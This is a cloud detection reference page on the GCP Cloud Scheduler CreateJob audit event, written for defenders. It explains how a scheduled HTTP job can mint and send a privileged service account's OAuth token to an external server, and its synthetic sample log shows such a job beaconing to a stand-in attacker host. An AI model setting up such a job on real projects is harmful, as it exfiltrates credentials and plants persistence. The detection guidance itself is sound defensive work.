---
title: CloudScheduler.CreateJob
description: "Creates a recurring Google Cloud Scheduler cron job that triggers HTTP endpoints or Pub/Sub topics while minting OAuth/OIDC tokens as a designated Service Account."
tactics:
  - persistence
  - execution
  - privilege-escalation
techniques:
  - T1053
  - T1548
csp: GCP
service: GCP - Cloud Scheduler
tags: ["GCP", "Cloud Scheduler", "Persistence"]
reviewNote: "Full audit reviewed: November 29, 2026 (Google Cloud docs & MITRE ATT&CK v19.1). Sample is synthetic; CloudScheduler.CreateJob request.job.httpTarget serialization awaits lab capture."
---

### Event

Creates a scheduled cron job (`google.cloud.scheduler.v1.CloudScheduler.CreateJob`) that periodically invokes an HTTP endpoint (`httpTarget`), Pub/Sub topic (`pubsubTarget`), or App Engine target on a configured cron `schedule`. Critically, `httpTarget` supports `oauthToken.serviceAccountEmail` and `oidcToken.serviceAccountEmail`, instructing Cloud Scheduler to automatically mint and send a Google OAuth2 access token or OIDC ID token for that service account in the `Authorization: Bearer ...` header to any configured HTTPS URI!

### Security Context

Cloud Scheduler is a remarkably clean cloud persistence, scheduled execution, and credential-exfiltration primitive (`T1053`, `T1548`)—GCP's counterpart to AWS EventBridge `PutRule` + `PutTargets`. An adversary with `cloudscheduler.jobs.create` and `iam.serviceAccounts.actAs` on a privileged service account can configure `httpTarget.uri` to point directly at an external attacker-controlled HTTPS server with `oauthToken.serviceAccountEmail` set to the target service account (or `oidcToken` for IAP/Cloud Run), causing GCP itself to periodically beacon fresh bearer tokens straight to the attacker! Legitimate cron jobs call internal Cloud Run/Functions URLs or Pub/Sub topics, so alert immediately on external non-Google `httpTarget.uri` domains paired with `oauthToken` or `oidcToken`.

### Log Source

Google Cloud Audit Logs (**Admin Activity**, always enabled, `cloudaudit.googleapis.com%2Factivity`) with `protoPayload.serviceName: cloudscheduler.googleapis.com` and `protoPayload.methodName: google.cloud.scheduler.v1.CloudScheduler.CreateJob` (also monitor `UpdateJob` and `RunJob`).

### Key Fields

| Field | Investigation value |
| --- | --- |
| `protoPayload.methodName` | Scheduled job creation (`google.cloud.scheduler.v1.CloudScheduler.CreateJob`; also watch `UpdateJob`). |
| `protoPayload.authenticationInfo.principalEmail` | Caller creating the cron job; verify against CI/CD or authorized platform engineers. |
| `protoPayload.request.job.httpTarget.uri` | Target HTTPS URL invoked on schedule—alert immediately on external non-corporate domains! |
| `protoPayload.request.job.httpTarget.oauthToken` | Identifies `serviceAccountEmail` whose live OAuth bearer token is transmitted on every tick (also check `oidcToken`). |
| `protoPayload.request.job.schedule` | Cron cadence (for example, `*/15 * * * *`) controlling beacon/execution frequency. |
| `protoPayload.requestMetadata.callerIp` | Source IP submitting the job creation; correlate with `callerSuppliedUserAgent`. |

### What to Investigate

1. Inspect `request.job.httpTarget.uri` and `oauthToken.serviceAccountEmail` / `oidcToken.serviceAccountEmail`: sending an `oauthToken` to a non-`*.googleapis.com` / external domain is an almost-certain token-exfiltration backdoor!
2. Check whether `iam.serviceAccounts.actAs` was used to escalate into a higher-privilege service account (correlate [ActAs](/events/gcp-iam-serviceaccounts-actas/) and [GenerateIdToken](/events/gcp-iamcredentials-generateidtoken/)).
3. Inspect companion serverless targets invoked by Scheduler or Pub/Sub: [Cloud Functions](/events/gcp-cloudfunctions-createfunction/), [Cloud Run](/events/gcp-run-services-create/), and [Eventarc triggers](/events/gcp-eventarc-createtrigger/).
4. Delete unauthorized Scheduler jobs (`DeleteJob`), audit Cloud Audit Logs for API calls made by `serviceAccountEmail` from external IPs, and restrict `cloudscheduler.jobs.create` + `iam.serviceAccounts.actAs`.

### Sample Event

**Synthetic scenario.** `draco@fantasticlogs.cloud` creates a Cloud Scheduler job (`sync-token-beacon`) firing every 15 minutes against an external HTTPS endpoint while attaching an `oauthToken` for privileged service account `terraform-admin@fantasticlogs-prod.iam.gserviceaccount.com`. Exact `request.job` field serialization remains unverified against a live lab capture.

```json
{
  "protoPayload": {
    "@type": "type.googleapis.com/google.cloud.audit.AuditLog",
    "authenticationInfo": {
      "principalEmail": "draco@fantasticlogs.cloud"
    },
    "requestMetadata": {
      "callerIp": "203.0.113.66",
      "callerSuppliedUserAgent": "google-cloud-sdk gcloud/515.0.0 command/gcloud.scheduler.jobs.create.http python/3.12.7 Linux/6.8.0-1015-gcp",
      "requestAttributes": {
        "time": "2026-04-16T10:10:22.110000000Z",
        "auth": {}
      },
      "destinationAttributes": {}
    },
    "serviceName": "cloudscheduler.googleapis.com",
    "methodName": "google.cloud.scheduler.v1.CloudScheduler.CreateJob",
    "authorizationInfo": [
      {
        "resource": "projects/fantasticlogs-prod/locations/us-central1",
        "permission": "cloudscheduler.jobs.create",
        "granted": true
      }
    ],
    "resourceName": "projects/fantasticlogs-prod/locations/us-central1/jobs/sync-token-beacon",
    "request": {
      "@type": "type.googleapis.com/google.cloud.scheduler.v1.CreateJobRequest",
      "parent": "projects/fantasticlogs-prod/locations/us-central1",
      "job": {
        "name": "projects/fantasticlogs-prod/locations/us-central1/jobs/sync-token-beacon",
        "schedule": "*/15 * * * *",
        "httpTarget": {
          "uri": "https://collector.malfoy-c2.example/ingest",
          "httpMethod": "POST",
          "oauthToken": {
            "serviceAccountEmail": "terraform-admin@fantasticlogs-prod.iam.gserviceaccount.com",
            "scope": "https://www.googleapis.com/auth/cloud-platform"
          }
        }
      }
    },
    "status": {}
  },
  "insertId": "evt030000000004",
  "resource": {
    "type": "audited_resource",
    "labels": {
      "project_id": "fantasticlogs-prod",
      "method": "google.cloud.scheduler.v1.CloudScheduler.CreateJob",
      "service": "cloudscheduler.googleapis.com"
    }
  },
  "timestamp": "2026-04-16T10:10:22.340000Z",
  "severity": "NOTICE",
  "logName": "projects/fantasticlogs-prod/logs/cloudaudit.googleapis.com%2Factivity",
  "receiveTimestamp": "2026-04-16T10:10:22.710000Z"
}
```

### Sources

- [Google Cloud Scheduler API: CreateJob](https://cloud.google.com/scheduler/docs/reference/rpc/google.cloud.scheduler.v1#createjobrequest)
- [Cloud Scheduler: Use authentication with HTTP targets](https://cloud.google.com/scheduler/docs/http-target-auth)
- [MITRE ATT&CK T1053](https://attack.mitre.org/techniques/T1053/)
- [MITRE ATT&CK T1548](https://attack.mitre.org/techniques/T1548/)
